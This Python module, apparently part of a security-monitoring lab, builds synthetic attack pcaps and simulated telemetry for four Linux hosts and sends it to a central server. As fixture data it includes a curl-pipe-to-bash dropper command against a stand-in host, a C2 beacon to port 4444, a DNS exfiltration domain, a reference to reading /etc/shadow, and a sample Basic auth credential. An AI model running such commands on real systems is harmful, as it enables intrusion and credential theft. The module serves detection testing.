"""Generates real Wireshark-compatible .pcap attack captures and multi-host Linux telemetry."""

from __future__ import annotations

import time
from pathlib import Path
from typing import Any, Dict, List, Tuple

import httpx

from ..agent.linux_tools import parse_auth_log, parse_lsof_deleted_pids, parse_ps_output, parse_ss_output
from ..models import FileIntegrityEvent, TelemetryBatch
from ..security import compute_agent_signature
from ..wireshark.pcap_engine import (
    build_ipv4_packet_frame,
    encode_dns_query_payload,
    read_pcap,
    write_pcap,
)


def generate_sample_pcaps(output_dir: Path) -> List[Path]:
    """Create authentic libpcap (.pcap) files openable in Wireshark GUI and `tshark -r`."""
    out = Path(output_dir)
    out.mkdir(parents=True, exist_ok=True)
    now = time.time()
    created: List[Path] = []

    # 1. TCP SYN Port Scan capture (`T1046`)
    syn_frames: List[Tuple[float, bytes]] = []
    scan_ports = [21, 22, 23, 25, 53, 80, 110, 139, 443, 445, 3306, 3389, 8080, 8443]
    for idx, port in enumerate(scan_ports):
        frame = build_ipv4_packet_frame(
            src_ip="203.0.113.99",
            dst_ip="10.20.1.15",
            protocol="TCP",
            src_port=45000 + idx,
            dst_port=port,
            tcp_flags=0x02,  # SYN
        )
        syn_frames.append((now + idx * 0.05, frame))
    # Add normal HTTP traffic too
    syn_frames.append(
        (
            now + 1.0,
            build_ipv4_packet_frame(
                src_ip="10.20.1.15",
                dst_ip="93.184.216.34",
                protocol="TCP",
                src_port=51200,
                dst_port=443,
                tcp_flags=0x18,  # PSH,ACK
            ),
        )
    )
    created.append(write_pcap(out / "syn_port_scan.pcap", syn_frames))

    # 2. C2 Beacon + DNS Tunneling capture (`T1071.004`, `T1571`)
    c2_frames: List[Tuple[float, bytes]] = []
    tunnel_domain = "a9f8c2e17b04d6f891a2b3c4d5e6f7890abc1234.tunnel.exfil.invalid"
    c2_frames.append(
        (
            now,
            build_ipv4_packet_frame(
                src_ip="10.20.1.22",
                dst_ip="8.8.8.8",
                protocol="DNS",
                src_port=53531,
                dst_port=53,
                payload=encode_dns_query_payload(tunnel_domain),
            ),
        )
    )
    c2_frames.append(
        (
            now + 0.5,
            build_ipv4_packet_frame(
                src_ip="10.20.1.22",
                dst_ip="198.51.100.44",
                protocol="TCP",
                src_port=50444,
                dst_port=4444,
                tcp_flags=0x18,
                payload=b"beacon-checkin:ubuntu-web-01",
            ),
        )
    )
    created.append(write_pcap(out / "c2_dns_beacon.pcap", c2_frames))

    # 3. Cleartext HTTP Credential Leak capture (`T1040`)
    http_payload = (
        b"GET /admin/login HTTP/1.1\r\n"
        b"Host: intranet.corp.local\r\n"
        b"Authorization: Basic YWRtaW46U3VwZXJTZWNyZXQxMjM=\r\n\r\n"
    )
    cred_frames = [
        (
            now,
            build_ipv4_packet_frame(
                src_ip="10.20.1.30",
                dst_ip="10.20.1.10",
                protocol="HTTP",
                src_port=49152,
                dst_port=80,
                tcp_flags=0x18,
                payload=http_payload,
            ),
        )
    ]
    created.append(write_pcap(out / "cleartext_creds.pcap", cred_frames))

    return created


def build_simulated_linux_batches(sample_dir: Path) -> List[Tuple[str, str, TelemetryBatch]]:
    """Build realistic Linux CLI + Wireshark PCAP telemetry batches for 4 virtual Linux hosts."""
    pcaps = {p.name: p for p in generate_sample_pcaps(sample_dir)}
    syn_packets = read_pcap(pcaps["syn_port_scan.pcap"])
    c2_packets = read_pcap(pcaps["c2_dns_beacon.pcap"])
    cred_packets = read_pcap(pcaps["cleartext_creds.pcap"])

    # Host 1: Compromised Web Server (nginx -> bash -> curl|sh + C2 DNS/port 4444 + deleted binary)
    web_ps = """
  101     1 root     0.2  0.5 systemd         /sbin/init
  812   101 www-data 1.4  2.1 nginx           nginx: worker process
 2401   812 www-data 8.9  1.5 bash            bash -c curl -s http://c2-dropper.lab.invalid/p.sh | bash
 2499  2401 www-data 3.2  0.8 memfd_implant   /tmp/.x11-unix/implant --beacon
"""
    web_lsof = "memfd_imp 2499 www-data txt REG 8,1 40960 192831 /tmp/.x11-unix/implant (deleted)"
    web_ss = """
Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
tcp   LISTEN 0      128    0.0.0.0:80         0.0.0.0:*         users:(("nginx",pid=812,fd=6))
tcp   ESTAB  0      0      10.20.1.22:50444   198.51.100.44:4444 users:(("memfd_implant",pid=2499,fd=3))
"""
    web_batch = TelemetryBatch(
        hostname="ubuntu-web-01",
        os_name="Linux",
        os_version="Ubuntu 24.04 LTS (6.8.0)",
        ip_address="10.20.1.22",
        cpu_percent=64.2,
        memory_percent=71.5,
        disk_percent=48.0,
        uptime_seconds=864200,
        firewall_status="enforcing (rules active)",
        tools_available=["ps", "ss", "lsof", "journalctl", "sha256sum", "iptables", "tshark"],
        active_users=["opsadmin"],
        processes=parse_ps_output(web_ps, deleted_pids=parse_lsof_deleted_pids(web_lsof)),
        sockets=parse_ss_output(web_ss),
        packets=c2_packets,
    )

    # Host 2: Auth Bastion under SSH Brute Force + SYN Scan (`auth.log` + `syn_port_scan.pcap`)
    auth_raw = "\n".join(
        [
            f"Dec 18 10:15:0{i} rhel-auth-01 sshd[901{i}]: Failed password for invalid user admin from 203.0.113.99 port {51000+i} ssh2"
            for i in range(6)
        ]
    )
    auth_ps = """
  100     1 root     0.1  0.3 systemd         /usr/lib/systemd/systemd
  540   100 root     0.5  0.8 sshd            sshd: /usr/sbin/sshd -D
"""
    auth_ss = """
Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
tcp   LISTEN 0      128    0.0.0.0:22         0.0.0.0:*         users:(("sshd",pid=540,fd=3))
"""
    auth_batch = TelemetryBatch(
        hostname="rhel-auth-01",
        os_name="Linux",
        os_version="RHEL 9.4 (5.14.0)",
        ip_address="10.20.1.15",
        cpu_percent=38.4,
        memory_percent=44.1,
        disk_percent=32.5,
        uptime_seconds=1420000,
        firewall_status="enforcing (rules active)",
        tools_available=["ps", "ss", "lsof", "journalctl", "sha256sum", "iptables", "tshark"],
        active_users=["secops"],
        processes=parse_ps_output(auth_ps),
        sockets=parse_ss_output(auth_ss),
        auth_events=parse_auth_log(auth_raw, source="/var/log/secure"),
        packets=syn_packets,
    )

    # Host 3: Database Server with Persistence Tampering + Ransomware FIM Burst
    db_ps = """
  100     1 root     0.3  0.6 systemd         /sbin/init
  910   100 postgres 2.4 18.2 postgres        /usr/lib/postgresql/16/bin/postgres
 3102   100 root    14.0  1.9 python3         python3 -c import tarfile; # cat /etc/shadow
"""
    db_fim = [
        FileIntegrityEvent(path="/etc/crontab", event_type="MODIFIED", sha256="aaaa" * 16, previous_sha256="bbbb" * 16, size_bytes=842, entropy=4.9),
        FileIntegrityEvent(path="/srv/pgdata/customers.db.locked", event_type="CREATED", sha256="cccc" * 16, size_bytes=40960, entropy=7.94),
    ]
    db_batch = TelemetryBatch(
        hostname="debian-db-02",
        os_name="Linux",
        os_version="Debian 12 (6.1.0)",
        ip_address="10.20.1.30",
        cpu_percent=82.1,
        memory_percent=79.4,
        disk_percent=67.0,
        uptime_seconds=432000,
        firewall_status="enforcing (rules active)",
        tools_available=["ps", "ss", "lsof", "sha256sum", "iptables", "tshark"],
        active_users=["dba"],
        processes=parse_ps_output(db_ps),
        sockets=[],
        file_events=db_fim,
        packets=cred_packets,
    )

    # Host 4: Healthy Monitoring Jumpbox
    healthy_ps = """
  100     1 root     0.1  0.4 systemd         /sbin/init
  620   100 root     0.2  0.7 sshd            /usr/sbin/sshd -D
"""
    healthy_ss = """
Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
tcp   LISTEN 0      128    0.0.0.0:22         0.0.0.0:*         users:(("sshd",pid=620,fd=3))
"""
    healthy_batch = TelemetryBatch(
        hostname="kali-sec-sensor",
        os_name="Linux",
        os_version="Kali Linux 2026.2",
        ip_address="10.20.1.50",
        cpu_percent=12.4,
        memory_percent=28.0,
        disk_percent=24.3,
        uptime_seconds=95000,
        firewall_status="enforcing (rules active)",
        tools_available=["ps", "ss", "lsof", "journalctl", "sha256sum", "iptables", "tshark", "tcpdump"],
        active_users=["soc_engineer"],
        processes=parse_ps_output(healthy_ps),
        sockets=parse_ss_output(healthy_ss),
    )

    return [
        ("ubuntu-web-01", "10.20.1.22", web_batch),
        ("rhel-auth-01", "10.20.1.15", auth_batch),
        ("debian-db-02", "10.20.1.30", db_batch),
        ("kali-sec-sensor", "10.20.1.50", healthy_batch),
    ]


def run_fleet_simulation(server_url: str, enrollment_token: str, sample_dir: Path) -> List[Dict[str, Any]]:
    """Enroll 4 simulated Linux hosts and ship their Linux CLI + PCAP batches to Central Server."""
    base = server_url.rstrip("/")
    results: List[Dict[str, Any]] = []
    batches = build_simulated_linux_batches(sample_dir)

    with httpx.Client(timeout=15.0) as client:
        for hostname, ip_addr, batch in batches:
            enroll_resp = client.post(
                f"{base}/api/v1/agents/enroll",
                json={
                    "enrollment_token": enrollment_token,
                    "hostname": hostname,
                    "os_name": batch.os_name,
                    "os_version": batch.os_version,
                    "ip_address": ip_addr,
                    "tools_available": batch.tools_available,
                    "tags": ["lab-sim", "linux-cli", "wireshark"],
                },
            )
            enroll_resp.raise_for_status()
            creds = enroll_resp.json()
            body_bytes = batch.model_dump_json().encode("utf-8")
            ts = str(int(time.time()))
            sig = compute_agent_signature(creds["agent_secret"], "POST", "/api/v1/agents/telemetry", ts, body_bytes)
            tel_resp = client.post(
                f"{base}/api/v1/agents/telemetry",
                content=body_bytes,
                headers={
                    "X-Agent-Id": creds["agent_id"],
                    "X-Timestamp": ts,
                    "X-Signature": sig,
                    "Content-Type": "application/json",
                },
            )
            tel_resp.raise_for_status()
            results.append(tel_resp.json())
    return results
